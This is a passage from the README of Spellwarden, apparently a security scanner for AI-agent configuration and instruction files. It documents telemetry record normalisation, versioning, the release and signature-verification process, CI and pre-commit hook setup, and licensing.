- **Dialects** (`DIALECTS`), the first that matches: `claude_code` (span names `claude_code.*`, and Claude Code's log events), `claude_platform` (span names `anthropic.*` from the service `claude-platform`), `openinference` (`openinference.span.kind`), `genai_legacy` (`gen_ai.system` without `gen_ai.provider.name`), `genai` (`gen_ai.operation.name` or `gen_ai.provider.name`), `mcp` (`mcp.method.name`). A span of no dialect is ignored. Log records are kept for Claude Code's events (`api_request`, `api_error`, `tool_result`, `tool_decision`, `safety_event`, `skill_activated`, `mcp_server_connection`, `user_prompt`, `assistant_response`) and GenAI's content events.
- **Record kinds** (`RECORD_KINDS`): `agent`, `model`, `tool`, `mcp`, `decision`, `connection`, `skill`, `content`, `other`. A record is `counted` when its kind is one of the first seven, except Claude Code's beta spans (Claude Code is counted from its log events) and a `safety_event` with no `tool_decision` to fold into. `other` records (chains, retrievers, Claude Code's execution and hook spans) are kept up to 100 a request or twice the counted ones, whichever is more.
- **Fields of a record** (`Record`): the signal, dialect, kind, `counted` and the resource; the scope name; trace, span and parent span ids; the name; start, end and duration; MCP side (`client` or `server`); status (`ok`, `error`, `unset`), the error type and the JSON-RPC status code; the session (`conversation` or `session`, and its id); the GenAI operation, agent name, provider, model and token counts; the tool name, call id and type; the MCP method, server name, server address and port; the URL (scheme, host, port and path only, with path segments that look like tokens replaced by `***`) and its identity hash; the skill name and source URI; the decision kind, outcome, source, category, reason code and rule source; and `names_redacted`, true when the producer sent a placeholder instead of a real name. Identifiers and names are never masked: they have control characters removed, are NFC and are cut to a fixed length.
- **Resources** (`ResourceInfo`): `service.name` (or `unknown_service`), `service.version`, `deployment.environment.name` and `telemetry.sdk.language`. Nothing else.
- **Content** (`CONTENT_KINDS`: `system`, `input`, `output`, `tool_arguments`, `tool_result`, `prompt`, `response`) is a closed list of named attributes and events, such as `gen_ai.input.messages`, `gen_ai.tool.call.arguments`, OpenInference's `input.value` and Claude Code's `prompt`. It is built only when asked for (`normalise(request, content=True)`), cut to 32 KiB an item and 128 KiB a record, and returned apart from the record's fields. Spellwarden's service drops it unless your organisation turned content storage on, and masks credentials in it before storing it for 30 days.
- **Bounds** (`DEFAULT_LIMITS`): at most 20,000 records a request and values nested 16 deep (a request past either is refused); at most 512 attributes on any one item and 256 events on a span, and 1 MiB for one value (the rest is skipped or cut, and counted).

The receiver refuses bodies over 4 MiB as sent or 16 MiB decompressed: batch at 2,000 records, or turn gzip on.

## Versions

`spellwarden_scan.__version__` is the package version and `spellwarden_scan.RULES_VERSION` (`YYYY.MM.N`) the rule set's. A change to what any rule detects bumps both the rules version and the package minor version; a fix anywhere else bumps the patch. Every scan result carries both, so a stored finding always says which rules produced it. `jcs_canonicalize` is RFC 8785; `canonical_json` (the pack hash) and `canonical_sha256` (the package hash) are not, and no signature is ever checked against them.

## Releases

Releases are built and published by GitHub Actions through PyPI trusted publishing (OpenID Connect): a push of a tag `vX.Y.Z` whose version equals the one in `pyproject.toml` builds the sdist and the wheel and publishes them from the `pypi` environment. No API token exists anywhere. The sources are checked on Python 3.11, 3.12 and 3.13 on Linux, and on Python 3.13 on Windows, on every push; every workflow is checked with `actionlint`. Before anything is published, the release workflow's `gateway-exports` job runs ToolHive v0.65.0 and Docker MCP Gateway v0.44.3 on the baseline pack's exports in front of a fixture MCP server (Linux, with Docker). Since 1.31.0 it also runs agentgateway v1.8.1, its binary checked against a recorded SHA-256, on the agentgateway export of the baseline pack and the fixture server's pin written by `lock --approve`, with the server started through `spellwarden guard`: an unchanged server keeps its approved tools, a server changed after approval has its tools withheld, and the allow rule refuses a tool that was never approved. Before anything is published, the `rule-benchmark` job installs the built wheel on Linux and Windows, fetches the benchmark's sets from their sources, checks every file against its recorded hash and measures the rules; a failed fetch, a changed file or numbers that differ from the entry committed for the version stop the release, and the table is attached to the GitHub release as `rule-benchmark.json` and `rule-benchmark.md`.

## Development

```
make check     # ruff, pytest, uv build
```

`tests/test_pure.py` fails the build if any module of `spellwarden_scan` reaches for the network, the file system or the environment; `tests/test_network_boundary.py` fails it if any module of `spellwarden_cli` other than the prober's fetcher (`net.py`), the usage ping (`ping.py`), the comment poster (`forge.py`), the API client of connected mode (`api.py`) and, since 1.17.0, the model client of `--analyze` (`model_client.py`) can reach the network; `tests/test_fixture_coverage.py` fails it if a rule lacks a positive or a negative fixture. Every test runs offline: HTTP exchanges are recorded under `tests/recorded/` and git repositories are made by the tests.

`make benchmark` runs the rule benchmark with this checkout's scanner (it needs the network for the first fetch); `benchmarks/README.md` says how to run it against a released version.

## Use it in CI

The same scanner runs in three wrappers, released with one version number. The Action and the component release at the same version.

**GitHub Actions.** Pin the Action by commit and keep the version in a comment. The workflow, not the Action, grants the permissions:

```yaml
on: [pull_request]
permissions:
  contents: read
  security-events: write   # code scanning alerts
  pull-requests: write     # the pull request comment
jobs:
  spellwarden:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@<commit>
      - uses: spellwarden-ai/scan@<commit of v1.0.0>  # v1.0.0
```

Inputs, outputs and the behaviour on forks and Dependabot pull requests: [github.com/spellwarden-ai/scan](https://github.com/spellwarden-ai/scan). On a pull request the settings file and the baseline are read from the base commit (see "Settings"): keep `actions/checkout`'s default persisted credentials, or set `fetch-depth: 0`.

**GitLab CI/CD.**

```yaml
include:
  - component: gitlab.com/spellwarden-ai/scan/scan@1.0.0
```

Inputs, the comment token and the merge request comparison: [gitlab.com/spellwarden-ai/scan](https://gitlab.com/spellwarden-ai/scan). The merge request job clones with `GIT_DEPTH: "0"`, so the settings file and the baseline can be read from the merge base.

**The dashboard line and the badge offer.** Both wrappers take an input `invite` (since 1.26.0, `true` by default): `false` leaves the dashboard line and the README badge offer out of the job summary and the comment, as `--no-invite` does. See "Links in the Markdown report".

**Anywhere else.** `pipx run spellwarden==1.0.0 scan`, or the image `ghcr.io/spellwarden-ai/spellwarden:1.0.0`.

### Pre-commit hook

Since 1.18.0 this repository is a hook repository of the [pre-commit framework](https://pre-commit.com) (`.pre-commit-hooks.yaml`; guide: [spellwarden.ai/docs/pre-commit](https://spellwarden.ai/docs/pre-commit?utm_source=github&utm_medium=readme&utm_campaign=pre-commit)). In your `.pre-commit-config.yaml`:

```yaml
repos:
  - repo: https://github.com/spellwarden-ai/spellwarden
    rev: v1.24.0
    hooks:
      - id: spellwarden
        # args: [--preset, low-noise]   # any `spellwarden scan` option
        # args: [--follow-links]        # also judge linked directories in instruction folders
```

The framework (pre-commit 3.2.0 or later) installs the scanner from the tagged release into an environment of its own and runs `spellwarden scan --staged` at the repository root, at the stages `pre-commit`, `pre-push` and `manual`, when a commit changes agent content: a `SKILL.md`, anything under a folder named `skills`, `.claude`, `.cursor`, `.codex`, `.gemini`, `.devin`, `.windsurf`, `.agents`, `.vscode`, `.claude-plugin`, `.spellwarden` or `.well-known` or under `.github/hooks`, `.github/instructions`, `.github/agents` or `.github/copilot`, an MCP configuration file, a plugin's `hooks/hooks.json`, an instruction file (`CLAUDE.local.md`, `AGENTS.override.md`, `AGENTS.local.md` and `AGENT.md` among them) or an agent card. Since 1.19.0 the hook judges the staged content only (see "What a scan reads"): the whole repository as the git index holds it, never an untracked file or a change that is not staged, with `.spellwarden/config.yml` and the baseline as staged, so a file left out of the commit can neither fail it nor exclude what it holds. At `pre-commit` that is the content being committed; at `pre-push` and `manual` (a `pre-commit run --all-files` in CI among them) it is the checked-out commit plus whatever is staged. On a pull or merge request in CI the hook therefore reads the request's own settings file and baseline, where the Action and the GitLab component read the base revision's: keep one of those, or a scan without `--staged`, as the check that decides a merge. A change the file filter misses is judged on the next run and in CI: a change to a local plugin's `commands/` or `agents/`, and, with `args: [--follow-links]`, a change inside the directory a followed link names (`shared-rules/`), is not matched by the file filter. The hook sends nothing to Spellwarden: it never uploads to connected mode, never sends the usage ping, in CI or outside it, and ignores `SPELLWARDEN_ORG` and `SPELLWARDEN_API_KEY` with a notice, and in CI says with another notice when the settings require connected mode (`connected.required: true`), which it does not evaluate; `--probe` and `--analyze` in the hook's `args` still reach the servers and the model endpoint you name. Its exit code is the scanner's: findings at `--fail-on` (default high) stop the commit (exit 1), and so does an incomplete scan (exit 2) or, with `--locked`, a stale lock (exit 3). To commit once without it: `SKIP=spellwarden git commit`.

### Verifying what you run

Every surface of a release is signed, and one manifest ties them together.

```sh
# The PyPI files: PEP 740 attestations from trusted publishing
pip download spellwarden==1.0.0 --no-deps -d .
uvx pypi-attestations verify pypi --repository https://github.com/spellwarden-ai/spellwarden \
  pypi:spellwarden-1.0.0-py3-none-any.whl

# The image: keyless cosign signature and build provenance (the provenance also names the wheel inside it).
# The signature is in cosign 3's format: use cosign 3.0 or later (cosign 2 reports "no signatures found").
cosign verify ghcr.io/spellwarden-ai/spellwarden:1.0.0 \
  --certificate-identity https://github.com/spellwarden-ai/spellwarden/.github/workflows/release.yml@refs/tags/v1.0.0 \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
gh attestation verify oci://ghcr.io/spellwarden-ai/spellwarden:1.0.0 --repo spellwarden-ai/spellwarden

# The Action and component tags: SSH-signed by the key in this repository's allowed_signers file
curl -fsSLO https://raw.githubusercontent.com/spellwarden-ai/spellwarden/main/allowed_signers
git clone https://github.com/spellwarden-ai/scan.git && \
  git -C scan -c gpg.ssh.allowedSignersFile="$PWD/allowed_signers" tag -v v1.0.0
git clone https://gitlab.com/spellwarden-ai/scan.git scan-gitlab && \
  git -C scan-gitlab -c gpg.ssh.allowedSignersFile="$PWD/allowed_signers" tag -v 1.0.0

# The release manifest: the wheel hash, the image digest and both tag commits, attested
gh release download v1.0.0 --repo spellwarden-ai/spellwarden --pattern release-manifest.json
gh attestation verify release-manifest.json --repo spellwarden-ai/spellwarden
```

The manifest's `wheel_sha256` equals the hash pinned in the Action's `requirements.txt`, its `image_digest` the digest in the component's `templates/scan.yml`, and its `action_commit` and `component_commit` the commits of the two tags.

## License

Apache-2.0. See `LICENSE`.
